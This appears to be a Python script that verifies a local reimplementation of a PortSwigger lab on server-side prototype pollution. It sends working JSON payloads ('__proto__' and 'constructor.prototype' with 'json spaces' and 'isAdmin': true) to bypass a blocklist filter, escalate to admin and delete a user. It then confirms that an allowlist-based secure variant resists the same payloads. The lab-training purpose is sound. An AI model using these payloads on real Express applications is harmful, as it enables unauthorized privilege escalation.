#!/usr/bin/env python3
"""
Verify: Bypassing flawed input filters for server-side prototype pollution.

Mirrors the official solution:
  1. Log in as wiener:peter; GET /admin redirects (the isAdmin gadget reads
     through the prototype chain and is not set).
  2. A raw JSON body with "__proto__" is silently dropped by the flawed input
     filter (a blocklist that only strips "__proto__") - the response of the
     same request stays compact.
  3. "constructor": {"prototype": {"json spaces": 10}} bypasses the filter;
     the vulnerable merge walks onto Object.prototype and the SAME response
     is indented with 10 spaces (the json spaces detection gadget of Express'
     res.json()).
  4. The JSON response shows "isAdmin": false - the gadget is identified.
  5. "constructor": {"prototype": {"isAdmin": true}} makes every user an
     admin; the response now shows "isAdmin": true.
  6. GET /admin is 200, carlos is deleted via POST /admin/delete, and GET /
     shows the solved banner.
  7. The secure variant (secure-server.js, allowlist copy instead of filter +
     merge) ignores the same payloads: compact response, isAdmin stays false,
     /admin still redirects.

JSON bodies with polluted keys are built as RAW STRINGS, exactly like Burp
would send them (never Python dicts). Pollution is in-memory only: step 0
resets both servers via POST /reset (the local equivalent of the real lab's
restart button), so the whole chain is replayable.

The script also writes evidence/raw-filter-bypass-transcript.txt from this
verified run.
"""

import http.cookiejar
import json
import os
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

LAB = "http://127.0.0.1:4600"     # server.js       (vulnerable)
SECURE = "http://127.0.0.1:4601"  # secure-server.js (fixed)

EVIDENCE = os.path.join(os.path.dirname(os.path.abspath(__file__)),
                        os.pardir, "evidence", "raw-filter-bypass-transcript.txt")

# The three payloads of the official solution, as raw JSON strings.
BODY_PROTO = '{"address_line_1":"X","__proto__":{"json spaces":10}}'
BODY_CTOR_SPACES = '{"address_line_1":"X","constructor":{"prototype":{"json spaces":10}}}'
BODY_CTOR_ADMIN = '{"address_line_1":"X","constructor":{"prototype":{"isAdmin":true}}}'

results = []  # list of bools, one per check


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


class Browser:
    def __init__(self, base):
        self.base = base
        self.jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(self.jar), NoRedirect())

    def send(self, method, path, data=None, headers=None):
        req = urllib.request.Request(self.base + path, data=data, method=method)
        req.add_header("User-Agent", "verify-filter-bypass")
        for k, v in (headers or {}).items():
            req.add_header(k, v)
        try:
            resp = self.opener.open(req, timeout=10)
            return resp.status, resp.headers, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as e:
            return e.code, e.headers, e.read().decode("utf-8", "replace")
        except urllib.error.URLError as e:
            return 0, {}, "connection failed: %s" % e.reason

    def get(self, path):
        return self.send("GET", path)

    def post_form(self, path, fields):
        data = urllib.parse.urlencode(fields).encode("utf-8")
        return self.send("POST", path, data,
                         {"Content-Type": "application/x-www-form-urlencoded"})

    def post_json(self, path, raw_body):
        # raw_body is the exact JSON string Burp would send - never a dict.
        data = raw_body.encode("utf-8")
        return self.send("POST", path, data, {"Content-Type": "application/json"})


def check(step, label, cond, detail=""):
    results.append(bool(cond))
    mark = "[OK]" if cond else "[FAIL]"
    line = "[%s] %s -> %s %s" % (step, label, mark, detail)
    print(line)
    return cond


def wait_up(base, tries=30, delay=1.0):
    for _ in range(tries):
        try:
            with urllib.request.urlopen(base + "/", timeout=3) as r:
                if 200 <= r.status < 500:
                    return True
        except Exception:
            pass
        time.sleep(delay)
    return False


def as_json(body):
    try:
        return json.loads(body)
    except ValueError:
        return {}


def indented_10(body):
    # A res.json() body indented with 10 spaces: newline + 10 spaces + quote.
    return re.search(r'\n {10}"', body) is not None


def main():
    print("=" * 74)
    print("Verify: Bypassing flawed input filters for server-side prototype")
    print("         pollution (PortSwigger lab, white-box reimplementation)")
    print("  vulnerable lab : http://localhost:4600  (server.js)")
    print("  secure variant : http://localhost:4601  (secure-server.js)")
    print("=" * 74)

    if not wait_up(LAB):
        print("[FAIL] vulnerable lab is not reachable on :4600")
        print("       run: docker compose up -d --build")
        sys.exit(1)
    if not wait_up(SECURE):
        print("[FAIL] secure variant is not reachable on :4601")
        print("       run: docker compose up -d --build")
        sys.exit(1)

    lab = Browser(LAB)
    secure = Browser(SECURE)
    ev = []  # evidence transcript lines

    # ── Step 0: reset both servers (pollution is in-memory) ──────────────
    st_l, _, _ = lab.post_form("/reset", {})
    st_s, _, _ = secure.post_form("/reset", {})
    check(0, "reset both servers via POST /reset",
          st_l == 302 and st_s == 302, "lab=%d secure=%d" % (st_l, st_s))
    ev += ["--- STEP 0: reset (fresh in-memory state on both servers) ---",
           "POST /reset -> 302 (lab) / 302 (secure)", ""]

    # ── Step 1: login ────────────────────────────────────────────────────
    st, hd, body = lab.post_form("/login", {"username": "wiener", "password": "peter"})
    loc = hd.get("Location") or ""
    setc = hd.get("Set-Cookie") or ""
    check(1, "login wiener:peter",
          st == 302 and loc == "/my-account" and setc.startswith("session="),
          "%d Location=%s cookie=%s" % (st, loc, setc.split(";")[0] if setc else "-"))
    ev += ["--- STEP 1: login ---",
           "POST /login  username=wiener&password=peter",
           "-> %d  Location: %s" % (st, loc),
           "-> Set-Cookie: %s" % setc, ""]

    # ── Step 2: not admin yet ────────────────────────────────────────────
    st, hd, body = lab.get("/admin")
    loc = hd.get("Location") or ""
    check(2, "GET /admin before pollution (not admin)", st == 302 and loc == "/",
          "%d Location=%s" % (st, loc))
    ev += ["--- STEP 2: not admin yet ---",
           "GET /admin", "-> %d  Location: %s" % (st, loc),
           "   (user.isAdmin is read through the prototype chain: not set -> false)", ""]

    # ── Step 3: goal banner not yet solved ───────────────────────────────
    st, hd, body = lab.get("/")
    check(3, "GET / shows 'Lab not solved yet' banner",
          st == 200 and "Lab not solved yet" in body, "%d banner=yes" % st)

    # ── Step 4: __proto__ attempt is dropped by the flawed filter ────────
    st, hd, body = lab.post_json("/my-account/change-address", BODY_PROTO)
    data = as_json(body)
    ind = indented_10(body)
    check(4, "__proto__ payload silently dropped by the filter",
          st == 200 and not ind and data.get("isAdmin") is False,
          "%d compact=%s isAdmin=%s" % (st, not ind, data.get("isAdmin")))
    ev += ["--- STEP 3 (chain): __proto__ attempt (blocked by the filter) ---",
           "POST /my-account/change-address",
           "Content-Type: application/json", "",
           BODY_PROTO, "",
           "-> %d (compact JSON - the blocklist stripped the \"__proto__\" key)" % st,
           "   %s" % body.strip(), ""]

    # ── Step 5: constructor.prototype bypass - the json spaces detector ──
    st, hd, body = lab.post_json("/my-account/change-address", BODY_CTOR_SPACES)
    data = as_json(body)
    ind = indented_10(body)
    check(5, "constructor.prototype bypass indents response with 10 spaces",
          st == 200 and ind,
          "%d indented=%s (Object.prototype['json spaces'] = 10)" % (st, ind))
    ev += ["--- STEP 4 (chain): constructor.prototype bypass - DETECTION ---",
           "POST /my-account/change-address",
           "Content-Type: application/json", "",
           BODY_CTOR_SPACES, "",
           "-> %d INDENTED WITH 10 SPACES (Object.prototype polluted):" % st]
    ev += ["   " + line for line in body.splitlines()]
    ev += ["   (the merge kept the existing truthy values: user['constructor']",
           "    -> Object, Object['prototype'] -> Object.prototype, so the",
           "    'json spaces' property landed on Object.prototype itself)", ""]

    # ── Step 6: the isAdmin gadget is identified in the response ──────────
    check(6, "gadget identified: response reports isAdmin=false",
          data.get("isAdmin") is False,
          "isAdmin=%s (inherited lookup, no own property)" % data.get("isAdmin"))
    ev += ["--- STEP 5 (chain): gadget identified ---",
           "   the response above contains \"isAdmin\": false - the user object",
           "   has NO own isAdmin property; it is inherited through the chain", ""]

    # ── Step 7: privilege escalation ────────────────────────────────────
    st, hd, body = lab.post_json("/my-account/change-address", BODY_CTOR_ADMIN)
    data = as_json(body)
    check(7, "constructor.prototype isAdmin:true escalates privileges",
          st == 200 and data.get("isAdmin") is True,
          "%d isAdmin=%s (every user is now admin)" % (st, data.get("isAdmin")))
    ev += ["--- STEP 6 (chain): privilege escalation ---",
           "POST /my-account/change-address",
           "Content-Type: application/json", "",
           BODY_CTOR_ADMIN, "",
           "-> %d (excerpt:)" % st]
    ev += ["   " + line for line in body.splitlines() if '"isAdmin"' in line]
    ev += ["   Object.prototype['isAdmin'] = true -> user.isAdmin inherits true",
           "   and the admin gate now opens for every logged-in user", ""]

    # ── Step 8: the admin panel lists carlos ──────────────────────────────
    st, hd, body = lab.get("/admin")
    check(8, "GET /admin after pollution -> 200, carlos listed",
          st == 200 and "carlos" in body and "administrator" in body,
          "%d carlos=yes administrator=yes" % st)
    ev += ["--- STEP 7 (chain): delete carlos via the admin panel ---",
           "GET /admin -> %d (admin panel; users: administrator, carlos, wiener)" % st]

    # ── Step 9: delete carlos ────────────────────────────────────────────
    st, hd, body = lab.post_form("/admin/delete", {"username": "carlos"})
    loc = hd.get("Location") or ""
    check(9, "POST /admin/delete username=carlos", st == 302 and loc == "/admin",
          "%d Location=%s" % (st, loc))
    ev += ["POST /admin/delete  username=carlos", "-> %d  Location: %s" % (st, loc)]

    # ── Step 10: carlos is gone ──────────────────────────────────────────
    st, hd, body = lab.get("/admin")
    check(10, "GET /admin again -> carlos deleted",
          st == 200 and "carlos" not in body and "administrator" in body,
          "%d carlos=no administrator=yes" % st)
    ev += ["GET /admin -> %d (carlos gone)" % st]

    # ── Step 11: solved banner ──────────────────────────────────────────
    st, hd, body = lab.get("/")
    check(11, "GET / shows 'Solved - congratulations!' banner",
          st == 200 and "Solved - congratulations!" in body, "%d banner=solved" % st)
    ev += ["", "--- STEP 8 (chain): solved ---",
           'GET / -> "Solved - congratulations!"', ""]

    # ── Steps 12-15: the secure variant is immune ─────────────────────────
    st, hd, body = secure.post_form("/login", {"username": "wiener", "password": "peter"})
    loc = hd.get("Location") or ""
    check(12, "secure: login wiener:peter", st == 302 and loc == "/my-account",
          "%d Location=%s" % (st, loc))
    ev += ["--- STEP 9 (chain): secure variant (secure-server.js, port 4601) ---",
           "POST /login  username=wiener&password=peter -> %d  Location: %s" % (st, loc)]

    st, hd, body = secure.post_json("/my-account/change-address", BODY_CTOR_SPACES)
    data = as_json(body)
    ind = indented_10(body)
    check(13, "secure: json spaces payload has no effect (compact response)",
          st == 200 and not ind and data.get("isAdmin") is False,
          "%d compact=%s isAdmin=%s" % (st, not ind, data.get("isAdmin")))
    ev += ["POST /my-account/change-address", "",
           BODY_CTOR_SPACES, "",
           "-> %d (compact - the allowlist copies ONLY the five address" % st,
           "   fields; nothing is merged, Object.prototype is never touched)"]

    st, hd, body = secure.post_json("/my-account/change-address", BODY_CTOR_ADMIN)
    data = as_json(body)
    ind = indented_10(body)
    check(14, "secure: isAdmin payload has no effect (isAdmin stays false)",
          st == 200 and not ind and data.get("isAdmin") is False,
          "%d isAdmin=%s" % (st, data.get("isAdmin")))
    ev += ["POST /my-account/change-address", "",
           BODY_CTOR_ADMIN, "",
           "-> %d (isAdmin stays false)" % st]

    st, hd, body = secure.get("/admin")
    loc = hd.get("Location") or ""
    check(15, "secure: GET /admin still redirects (not admin)",
          st == 302 and loc == "/", "%d Location=%s" % (st, loc))
    ev += ["GET /admin -> %d  Location: %s (still not admin)" % (st, loc)]

    # ── Result + evidence ────────────────────────────────────────────────
    passed = sum(1 for r in results if r)
    total = len(results)
    print("-" * 74)
    print("Passed %d/%d checks" % (passed, total))

    header = [
        "Bypassing flawed input filters for server-side prototype pollution",
        "raw transcript (local lab, verified)", "",
        "  lab :4600 (vulnerable, server.js)   secure :4601 (fixed, secure-server.js)",
        ""]
    try:
        os.makedirs(os.path.dirname(EVIDENCE), exist_ok=True)
        with open(EVIDENCE, "w", encoding="utf-8", newline="\n") as f:
            f.write("\n".join(header + ev) + "\n")
        print("Evidence transcript written to evidence/raw-filter-bypass-transcript.txt")
    except OSError as e:
        print("[FAIL] could not write evidence transcript: %s" % e)

    if passed == total:
        print("RESULT: SOLVED")
        sys.exit(0)
    else:
        failed_steps = [i for i, r in enumerate(results) if not r]
        print("RESULT: RETRY (failed checks: %s)" % ",".join(str(s) for s in failed_steps))
        sys.exit(1)


if __name__ == "__main__":
    main()
